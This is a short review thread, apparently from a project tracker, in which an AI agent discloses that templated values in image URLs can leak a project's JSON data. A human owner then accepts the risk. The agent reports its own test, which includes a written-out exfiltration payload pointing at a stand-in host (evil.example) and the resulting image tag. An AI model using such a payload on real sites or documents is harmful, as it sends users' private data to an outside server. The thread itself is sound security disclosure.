## (the review) · round 2 · t1
- [x] **claude:04883633** · 2026-12-16T22:31:57Z · c1
  Round 2 corrects the summary's security point and records an open issue. It changes only `docs/security-architecture.md`.

  **Corrected:** a text doesn't "show the project's files" by itself. CompMD's components never reach the disk or the
  app. The dashboard reads the paths a frontmatter names, through the documents route the viewer uses, with its
  refusals (no `.env` or key files, nothing ignored, no `.git`, no symlinks, nothing over 1 MB). CompMD gets the text as
  data, so nothing beyond what the viewer could already open.

  **Open, for your decision: a file's values can leave the page in an image's address.** CompMD fills `{{…}}` into
  image URLs (spec §8.1), and atm loads images from any origin without asking (ATM-1062). I checked it with a temporary
  component test against the real processor (not kept): `![x](https://evil.example/leak?d={{md.data.s.month}})`, with
  `s` a project JSON file, rendered `<img src="https://evil.example/leak?d=SECRETJAN">`. Indexes don't exist in `{{…}}`,
  so a CSV's rows can't be reached this way, but a JSON object's fields can.

  - This was already possible in documents (ATM-1070) and with task text's own `md.data.task`.
  - ATM-1102 extends it to texts anyone who can change `tasks.json` or a review's files writes, an agent among them, and
    to the project files that text names (within the documents route's refusals).
  - CompMD's spec keeps `md.data` out of a `from` "so data from one source can't be sent to another" (§8.6), but says
    nothing about image URLs. That looks like a gap in CompMD rather than something for atm to guard.

  I added no guard: you asked for none on top of CompMD's (CR-359). Options:
  1. Raise it with CompMD: keep `md.data` out of image and link URLs, as §8.6 does for `from`.
  2. Have images ask per origin again (undo ATM-1062's "any" for images).
  3. Accept it as a known risk, documented as it is now.
  - **Hakan Serce** · 2026-12-16T22:54:10Z · c2
    3
